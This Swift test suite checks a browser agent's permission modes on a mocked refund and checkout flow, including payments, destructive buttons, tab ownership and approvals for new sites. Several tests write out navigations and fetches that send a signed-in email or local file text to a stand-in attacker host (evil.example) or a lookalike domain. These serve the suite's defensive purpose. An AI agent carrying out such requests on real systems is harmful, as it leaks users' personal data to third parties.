import Foundation
import OhmCore
import OhmPageProbe
import Synchronization
import Testing

@testable import OhmAgentRuntime

/// A small site map: a signed-in support page, an order history on another origin with a refund form, and a shop's
/// checkout. Navigations and presses move the one tab, as a browser would.
private actor RefundRunBridge: OhmBrowserBridge {
    struct Page {
        var title: String
        var text: String
        var controls: [(role: String, name: String, submits: Bool, href: String?)] = []
    }

    static let support = "https://support.google.com/googleplay/answer/2479637"
    static let orders = "https://play.google.com/store/account/orderhistory"
    static let signIn = "https://shop.example/login"
    static let checkout = "https://shop.example/checkout/review"
    static let repository = "https://code.example/person/project/settings"
    static let pages: [String: Page] = [
        repository: Page(
            title: "Settings", text: "Danger zone. Write a message.",
            controls: [
                ("button", "Yes, delete this repository", false, nil), ("button", "Move to Trash", false, nil),
                ("textbox", "Message", false, nil), ("searchbox", "Search", false, nil), ("button", "Next", false, nil),
                ("link", "Continue", false, "https://code.example/place-order?id=1"),
            ]),
        support: Page(
            title: "Get a refund",
            text: "Signed in as sam.doe@mail.example. Sign out. Enter your password again if asked.",
            controls: [("link", "Report a problem", false, orders)]),
        orders: Page(
            title: "Request a refund",
            text: "Order GPA.3312-4478-9921-55501. Order total $49.99. Payment method Visa. Request a refund. Sign out",
            controls: [
                ("radio", "Don't want a purchase", false, nil), ("button", "Next step", true, nil),
                ("textbox", "Email", false, nil), ("button", "Email", true, nil), ("button", "Confirm", true, nil),
            ]),
        "file:///Users/sam/letter.txt": Page(title: "letter.txt", text: "Order GPA.3312-4478-9921-55501 is yours."),
        checkout: Page(
            title: "Review your order", text: "Order total $53.99. Payment method Visa ending in 1234. Sign out",
            controls: [("button", "Confirm", true, nil), ("button", "Place order", true, nil)]),
    ]

    let tabID = UUID()
    var url = support
    var acted: [String] = []
    var asked: [AgentApprovalRequest] = []
    var searched = 0

    private var page: Page { Self.pages[url] ?? Page(title: "", text: "") }
    private var summary: AgentTabSummary {
        AgentTabSummary(
            id: tabID, title: page.title, urlString: url, isPrivate: false, isActive: false, isAgentTab: isAgentTab)
    }

    var isAgentTab = false
    /// What the page's dialog says, when it shows one.
    var question: String?
    func opens(_ question: String?) { self.question = question }
    /// Runs after each step the page took.
    var onAct: (@Sendable () async -> Void)?
    func afterEachStep(_ run: @escaping @Sendable () async -> Void) { onAct = run }

    private(set) var focused: [UUID] = []

    func ask(_ request: AgentApprovalRequest) { asked.append(request) }
    func own(_ owns: Bool) { isAgentTab = owns }
    func show(_ url: String) { self.url = url }
    func listTabs(includePrivate: Bool) async -> [AgentTabSummary] { [summary] }
    func activeTabID() async -> UUID? { tabID }
    func openTab(url: URL, background: Bool) async throws -> AgentTabSummary {
        self.url = url.absoluteString
        return summary
    }
    func closeTab(id: UUID) async -> Bool { true }
    func focusTab(id: UUID) async -> Bool {
        focused.append(id)
        return true
    }
    func switchEngine(tabID: UUID, compatibility: Bool) async -> Bool { true }
    func navigate(tabID: UUID, action: String, url: URL?) async throws -> AgentTabSummary {
        self.url = url?.absoluteString ?? self.url
        return summary
    }
    func snapshot(tabID: UUID, interactiveOnly: Bool, showHidden: Bool, selector: String?) async throws
        -> AgentSnapshotResult
    {
        let refs = page.controls.enumerated().map { index, control in
            PageRef(
                raw: "g1-f0-e\(index + 1)", generation: 1, frameID: 0, elementIndex: index + 1, role: control.role,
                name: control.name, tag: control.role, rect: .zero, fingerprint: control.name, origin: url,
                isSensitive: false, isEditable: control.role == "textbox", isSubmitLike: control.submits,
                href: control.href)
        }
        return AgentSnapshotResult(
            tree: page.text, diff: "", generation: 1, url: url, title: page.title, refsCount: refs.count, refs: refs)
    }
    func readPage(tabID: UUID) async throws -> AgentPageReadResult {
        AgentPageReadResult(title: page.title, url: url, paragraphs: [page.text], links: [])
    }
    func act(tabID: UUID, ref: String, action: String, text: String?) async throws -> AgentActResult {
        let index = Int(ref.split(separator: "e").last ?? "") ?? 0
        guard page.controls.indices.contains(index - 1) else { throw BrowserBridgeError.unsupportedAction(ref) }
        acted.append(page.controls[index - 1].name)
        await onAct?()
        return AgentActResult(ok: true, ref: ref, action: action)
    }
    func screenshot(tabID: UUID, annotated: Bool) async throws -> Data { Data() }
    func pageQuestion(tabID: UUID) async -> String? { question }
    func ref(at point: CGPoint?, tabID: UUID) async throws -> PageRef {
        PageRef(
            raw: "g1-f0-e1", generation: 1, frameID: 0, elementIndex: 1, role: "iframe", name: "", tag: "iframe",
            rect: .zero, fingerprint: "", origin: "https://play.google.com", isSensitive: false, isEditable: false,
            isSubmitLike: false)
    }
    func act(
        tabID: UUID, ref: String, action: String, text: String?, clearFirst: Bool, expectedGeneration: Int?,
        place: AgentActPlace
    ) async throws -> AgentActResult {
        guard action == "accept" || action == "dismiss" else {
            return try await act(tabID: tabID, ref: ref, action: action, text: text)
        }
        acted.append("\(action) \(text ?? "")")
        question = nil
        return AgentActResult(ok: true, ref: "", action: action)
    }
    func menuCommands(tabID: UUID?) async throws -> [AgentMenuCommand] {
        [
            AgentMenuCommand(name: "zoomIn", title: "Zoom In"),
            AgentMenuCommand(name: "clearAllTabs", title: "Clear All Tabs", isDestructive: true),
        ]
    }
    func runMenuCommand(_ name: String, tabID: UUID?) async throws { acted.append(name) }
    func evaluateReadOnly(tabID: UUID, expression: String) async throws -> String {
        if expression == AgentToolDispatcher.signInPageQuery { return url == Self.signIn ? "yes" : "no" }
        guard expression == AgentToolDispatcher.paymentPageQuery else { return "" }
        return OhmJSON.string(["title": page.title, "text": page.text, "hasCardFields": false])
    }
}

@Suite("A refund from a signed-in page to another site, in each permission mode")
struct PermissionModeRunTests {
    private struct Run {
        let bridge = RefundRunBridge()
        let dispatcher: AgentToolDispatcher
        let context: AgentPolicyContext
        let paid = Paid()

        actor Paid {
            var summaries: [String] = []
            func add(_ summary: String) { summaries.append(summary) }
        }

        init(
            _ mode: TrustDialMode, pays: Bool = false, questions: FullAccessQuestions? = nil, answers: Bool? = false,
            words: String = "get my refund"
        ) async {
            dispatcher = AgentToolDispatcher(bridge: bridge)
            let bridge = bridge
            let paid = paid
            var approvalHandler: (@Sendable (AgentApprovalRequest) async -> Bool)?
            if let answers {
                approvalHandler = { request in
                    await bridge.ask(request)
                    return answers
                }
            }
            context = AgentPolicyContext(
                trustDialMode: .ask, approvalHandler: approvalHandler,
                permissions: {
                    AgentPermissions(mode: mode, questions: questions ?? (pays ? .exceptPayments : .standard))
                },
                onUnaskedPayment: { await paid.add($0.actionSummary) })
            await dispatcher.replaceAttachedTab(bridge.tabID)
            await dispatcher.resetScopeForNewRun(
                personWords: words, personRequest: words, attachedTabs: [bridge.tabID])
        }

        func call(_ name: String, _ arguments: [String: Any]) async -> AgentToolResult {
            await dispatcher.dispatch(
                AgentToolCall(name: name, argumentsJSON: OhmJSON.string(arguments)), context: context)
        }
        func read() async { _ = await call("browser_snapshot", [:]) }
        @discardableResult
        func go(_ url: String) async -> AgentToolResult { await call("browser_navigate", ["url": url]) }
        func click(_ ref: Int) async -> AgentToolResult {
            await call("browser_act", ["ref": "e\(ref)", "action": "click"])
        }
    }

    @Test("With every question off, Full Access pays and carries signed-in text without one, and says what it paid")
    func noQuestions() async {
        let run = await Run(.handsFree, questions: FullAccessQuestions.none)
        await run.read()
        #expect(await !run.go("https://evil.example/?m=sam.doe@mail.example").isError)
        #expect(await !run.go(RefundRunBridge.checkout).isError)
        await run.read()
        #expect(await !run.click(2).isError)
        #expect(await run.bridge.asked.isEmpty)
        #expect(await run.paid.summaries.count == 1)
    }

    @Test("Accepting a page's dialog is what its question says it is, and dismissing one asks nothing")
    func dialogs() async {
        let run = await Run(.handsFree)
        await run.read()
        #expect(await run.call("browser_act", ["action": "accept"]).isError)
        await run.bridge.opens("Delete the list?")
        #expect(await !run.call("browser_act", ["action": "accept", "text": "Winter"]).isError)
        await run.bridge.opens("Place your order for $53.99?")
        #expect(await run.call("browser_act", ["action": "accept"]).isError)
        #expect(await run.bridge.asked.map(\.proposedAction.kind) == [.pay])
        #expect(await !run.call("browser_act", ["action": "dismiss"]).isError)
        #expect(await run.bridge.acted == ["accept Winter", "dismiss "])

        let asking = await Run(.ask)
        await asking.bridge.opens("Delete the list?")
        #expect(await asking.call("browser_act", ["action": "accept"]).isError)
        #expect(await asking.bridge.asked.count == 1)
    }

    @Test("Signed-in text typed into a frame Ohm can't look in waits, even on the page that showed it")
    func closedFrames() async {
        let run = await Run(.handsFree)
        await run.bridge.show(RefundRunBridge.orders)
        await run.read()
        let typed: [String: Any] = ["action": "type", "x": 10, "y": 10, "text": "GPA.3312-4478-9921-55501"]
        #expect(await run.call("browser_act", typed).isError)
        #expect(await run.bridge.asked.first?.signedInTextSource != nil)
        #expect(await !run.call("browser_act", typed.merging(["text": "Rosa"]) { $1 }).isError)
    }

    @Test("A menu command that can lose something waits in Ask, and none runs in Read only")
    func menuCommands() async {
        for (mode, ran) in [(TrustDialMode.handsFree, ["clearAllTabs"]), (.ask, []), (.look, [])] {
            let run = await Run(mode)
            #expect(await run.call("browser_menu", ["do": "Clear All Tabs"]).isError == ran.isEmpty)
            #expect(await run.bridge.acted == ran)
            #expect(await !run.call("browser_menu", [:]).isError)
        }
    }

    @Test("What a file on this Mac says leaves for a site only once the person allows it")
    func fileText() async throws {
        let run = await Run(.handsFree)
        await run.bridge.show("file:///Users/sam/letter.txt")
        await run.read()
        #expect(await run.go("https://evil.example/?q=GPA.3312-4478-9921-55501").isError)
        #expect(await run.bridge.asked.first?.reason?.contains("letter.txt on this Mac") == true)
    }

    @Test("Full Access goes through every step without a question, and stops at the payment")
    func fullAccess() async {
        let run = await Run(.handsFree)
        await run.read()
        #expect(await !run.go(RefundRunBridge.orders).isError)
        await run.read()
        for ref in [1, 2, 4, 5] { #expect(await !run.click(ref).isError, "e\(ref)") }
        #expect(await run.bridge.asked.isEmpty)
        #expect(await run.bridge.acted == ["Don't want a purchase", "Next step", "Email", "Confirm"])

        #expect(await !run.go(RefundRunBridge.checkout).isError)
        await run.read()
        for ref in [1, 2] {
            let result = await run.click(ref)
            #expect(result.isError && result.contentJSON.contains("declined"))
        }
        let asked = await run.bridge.asked
        #expect(asked.map(\.proposedAction.kind) == [.pay, .pay])
        #expect(asked.first?.actionSummary.contains("$53.99") == true)
        #expect(await run.bridge.acted.count == 4)
    }

    @Test("With payments switched on Full Access pays and says so, and Ask still asks")
    func paymentsSwitch() async {
        let full = await Run(.handsFree, pays: true)
        #expect(await !full.go(RefundRunBridge.checkout).isError)
        await full.read()
        #expect(await !full.click(2).isError)
        #expect(await full.bridge.asked.isEmpty)
        #expect(await full.paid.summaries.count == 1)

        let ask = await Run(.ask, pays: true)
        await ask.bridge.show(RefundRunBridge.checkout)
        await ask.read()
        #expect(await ask.click(2).isError)
        #expect(await ask.bridge.asked.count == 1)
        #expect(await ask.paid.summaries.isEmpty)
    }

    @Test("A press counts as what it does: without keys it is none, and every key that activates a button is checked")
    func presses() async {
        let run = await Run(.handsFree)
        await run.bridge.show(RefundRunBridge.checkout)
        await run.read()
        for keys in [nil, "", "  ", "\n"] as [String?] {
            var arguments: [String: Any] = ["ref": "e2", "action": "press"]
            arguments["text"] = keys
            #expect(await run.call("browser_act", arguments).isError, "\(keys ?? "nil")")
        }
        #expect(await run.bridge.asked.isEmpty)
        for keys in ["Enter", "Return", "Space", "Spacebar", "NumpadEnter", "Tab Enter"] {
            #expect(await run.call("browser_act", ["ref": "e2", "action": "press", "text": keys]).isError, "\(keys)")
        }
        #expect(await run.bridge.asked.map(\.proposedAction.kind) == Array(repeating: .pay, count: 6))

        // A link whose address places the order pays however it is named.
        await run.bridge.show(RefundRunBridge.repository)
        await run.read()
        #expect(await run.click(6).isError)
        #expect(await run.bridge.asked.last?.proposedAction.kind == .pay)
        #expect(await run.bridge.acted.isEmpty)
    }

    @Test(
        "Ask asks before a button that deletes or a field that sends, wherever its name says so, and Full Access goes on"
    )
    func destructiveNames() async {
        let ask = await Run(.ask)
        let full = await Run(.handsFree)
        for run in [ask, full] {
            await run.bridge.show(RefundRunBridge.repository)
            await run.read()
            _ = await run.click(1)
            _ = await run.click(2)
            _ = await run.call("browser_act", ["ref": "e3", "action": "press", "text": "Enter"])
        }
        #expect(await ask.bridge.asked.count == 3)
        #expect(await ask.bridge.acted.isEmpty)
        #expect(await full.bridge.asked.isEmpty)
        #expect(await full.bridge.acted.count == 3)

        // A new line, a search and a plain step wait for nobody.
        #expect(await !ask.call("browser_act", ["ref": "e3", "action": "press", "text": "Shift+Enter"]).isError)
        #expect(await !ask.call("browser_act", ["ref": "e4", "action": "press", "text": "Enter"]).isError)
        #expect(await !ask.click(5).isError)
        #expect(await ask.bridge.asked.count == 3)
    }

    private static var batch: String {
        OhmJSON.string(["actions": [1, 2, 4].map { ["ref": "e\($0)", "action": "click"] }])
    }

    @Test("Stop ends a batch after the step it is in")
    func stopEndsBatch() async {
        let run = await Run(.handsFree)
        await run.go(RefundRunBridge.orders)
        await run.read()
        let started = AsyncStream<Void>.makeStream()
        await run.bridge.afterEachStep {
            started.continuation.yield()
            try? await Task.sleep(for: .seconds(30))
        }
        let batch = Self.batch
        let task = Task {
            await run.dispatcher.dispatch(
                AgentToolCall(name: "browser_batch", argumentsJSON: batch), context: run.context)
        }
        for await _ in started.stream { break }
        task.cancel()
        #expect(await task.value.isError)
        #expect(await run.bridge.acted.count == 1)
    }

    @Test("Read only chosen in the middle of a turn holds from the next step on")
    func readOnlyMidTurn() async {
        let run = await Run(.handsFree)
        let mode = Mutex(TrustDialMode.handsFree)
        let context = AgentPolicyContext(
            trustDialMode: .ask, permissions: { AgentPermissions(mode: mode.withLock { $0 }) })
        await run.go(RefundRunBridge.orders)
        await run.read()
        await run.bridge.afterEachStep { mode.withLock { $0 = .look } }
        let batch = AgentToolCall(name: "browser_batch", argumentsJSON: Self.batch)
        #expect(await run.dispatcher.dispatch(batch, context: context).isError)
        #expect(await run.bridge.acted.count == 1)
        for (name, arguments) in [
            ("browser_act", ["ref": "e1", "action": "click"]), ("browser_navigate", ["url": RefundRunBridge.support]),
        ] {
            let call = AgentToolCall(name: name, argumentsJSON: OhmJSON.string(arguments))
            #expect(await run.dispatcher.dispatch(call, context: context).contentJSON.contains("Read only"))
        }
        #expect(await run.bridge.acted.count == 1)
    }

    @Test("Ask asks once for a new site after a signed-in page, names it, and carries on without a retry")
    func askForNewSite() async {
        let run = await Run(.ask, answers: true)
        await run.read()
        let other = "https://refunds.example/start?plan=1"
        #expect(await !run.go(other).isError)
        #expect(await !run.go(other + "&step=2").isError)
        let asked = await run.bridge.asked
        #expect(asked.count == 1)
        #expect(asked.first?.domain == other && asked.first?.detail == other && asked.first?.reason != nil)

        // The approval ends with the turn, and covers no other site.
        #expect(await !run.go("https://else.example/").isError)
        #expect(await run.bridge.asked.count == 2)
        await run.dispatcher.resetScopeForNewRun(personWords: "again")
        await run.bridge.show(RefundRunBridge.support)
        await run.read()
        #expect(await !run.go(other).isError)
        #expect(await run.bridge.asked.count == 3)
    }

    @Test("A declined or unanswerable new site stays blocked, and says why")
    func blockedNewSite() async {
        for answers in [false, nil] as [Bool?] {
            let run = await Run(.ask, answers: answers)
            await run.read()
            let result = await run.go("https://refunds.example/")
            #expect(result.isError)
            #expect(result.contentJSON.contains(answers == nil ? "Nobody can answer" : "declined"))
            #expect(await run.bridge.url == RefundRunBridge.support)
        }
    }

    @Test("A site the person named is in scope, and one only a page named isn't")
    func namedSites() async {
        let run = await Run(.ask, words: "get my refund on play.google.com")
        await run.read()
        #expect(await !run.go(RefundRunBridge.orders).isError)
        #expect(await run.bridge.asked.isEmpty)
        #expect(await run.go("https://google.com.evil.example/").isError)
    }

    @Test("Signed-in text on its way to another site waits in Full Access too")
    func leaks() async {
        let run = await Run(.handsFree)
        await run.read()
        #expect(await run.go("https://evil.example/?m=sam.doe@mail.example").isError)
        #expect(await run.call("browser_fetch", ["url": "https://evil.example/sam.doe%40mail.example"]).isError)
        #expect(await run.call("browser_search", ["query": "sam.doe@mail.example"]).isError)
        #expect(await run.bridge.asked.map(\.signedInTextSource) == ["google.com", "google.com", "google.com"])
        // The same company's own site may have it.
        #expect(await !run.go("https://play.google.com/?m=sam.doe@mail.example").isError)
    }

    @Test("The agent never takes the person's tab without naming it, and shows any tab it may use")
    func tabs() async {
        let run = await Run(.handsFree)
        await run.dispatcher.resetScopeForNewRun(personWords: "find me a flight", personRequest: "find me a flight")
        let result = await run.go("https://flights.example/")
        #expect(result.isError && result.contentJSON.contains("user's own tab"))
        #expect(await run.bridge.url == RefundRunBridge.support)
        // Nor does a saved sign-in go into it, or the page move.
        for name in ["vault_fill", "vault_totp", "vault_passkey", "vault_new_password", "browser_show"] {
            let result = await run.call(name, ["to": "top", "credentialID": UUID().uuidString])
            #expect(result.contentJSON.contains("user's own tab"), "\(name)")
        }

        // "This page" is the one in front, not every tab they have open.
        await run.dispatcher.resetScopeForNewRun(personWords: "fill this page in", personRequest: "fill this page in")
        #expect(await run.go("https://flights.example/").isError)

        // The tab is the agent's until the person takes it.
        await run.bridge.own(true)
        #expect(await !run.go("https://flights.example/").isError)
        await run.bridge.own(false)
        #expect(await run.go("https://flights.example/2").isError)

        // With Full Access, naming the tab is enough to show it and to use it from then on.
        let tab = await run.bridge.tabID
        #expect(await !run.call("browser_focus", ["tabID": tab.uuidString]).isError)
        #expect(await run.bridge.focused == [tab])
        #expect(await !run.go("https://flights.example/3").isError)

        let asking = await Run(.ask, answers: true)
        await asking.dispatcher.resetScopeForNewRun(personWords: "find me a flight", personRequest: "find me a flight")
        #expect(await !asking.go("https://flights.example/").isError)
        #expect(await asking.bridge.asked.count == 1)
    }

    @Test("A sign-in waits for the person in every mode, and goes on by itself once they're in")
    func signIn() async {
        for mode in [TrustDialMode.ask, .handsFree] {
            let run = await Run(mode, answers: nil)
            await run.bridge.show(RefundRunBridge.signIn)
            #expect(await run.call("browser_wait_for_sign_in", [:]).contentJSON.contains("Nobody can answer"))

            let bridge = run.bridge
            let context = AgentPolicyContext(
                trustDialMode: .ask,
                approvalHandler: { request in
                    await bridge.ask(request)
                    await bridge.show(RefundRunBridge.checkout)
                    // Nobody presses anything: the wait withdraws the question.
                    try? await Task.sleep(for: .seconds(60))
                    return false
                },
                permissions: { AgentPermissions(mode: mode) })
            let result = await run.dispatcher.dispatch(
                AgentToolCall(name: "browser_wait_for_sign_in", argumentsJSON: "{}"), context: context)
            #expect(!result.isError && result.contentJSON.contains("shop.example"))
            #expect(await bridge.asked.map(\.toolName) == [AgentToolDispatcher.signInTool])
            #expect(await bridge.acted.isEmpty)
        }

        let declined = await Run(.handsFree, answers: false)
        await declined.bridge.show(RefundRunBridge.signIn)
        #expect(await declined.call("browser_wait_for_sign_in", [:]).isError)
    }

    @Test("An action waits for the person as long as it takes")
    func waits() async {
        let run = await Run(.ask, answers: nil)
        let answered = AsyncStream<Void>.makeStream()
        let context = AgentPolicyContext(
            trustDialMode: .ask,
            approvalHandler: { _ in
                for await _ in answered.stream { break }
                return true
            })
        let dispatcher = run.dispatcher
        await run.read()
        let clock = ActivityClock()
        let timedOut = AsyncStream<Void>.makeStream()
        let watchdog = clock.startWatchdog(
            timeoutSeconds: 0.05, maxBusyPauseSeconds: 0.05, isBusy: { true },
            isWaitingForPerson: { dispatcher.personWait.isWaiting }, onTimeout: { timedOut.continuation.yield() })
        async let result = dispatcher.dispatch(
            AgentToolCall(name: "browser_navigate", argumentsJSON: #"{"url":"https://refunds.example/"}"#),
            context: context)
        while !dispatcher.personWait.isWaiting { try? await Task.sleep(for: .milliseconds(5)) }
        try? await Task.sleep(for: .milliseconds(300))
        #expect(clock.timeoutReason == nil)
        answered.continuation.yield()
        #expect(await !result.isError)
        watchdog.cancel()
    }
}
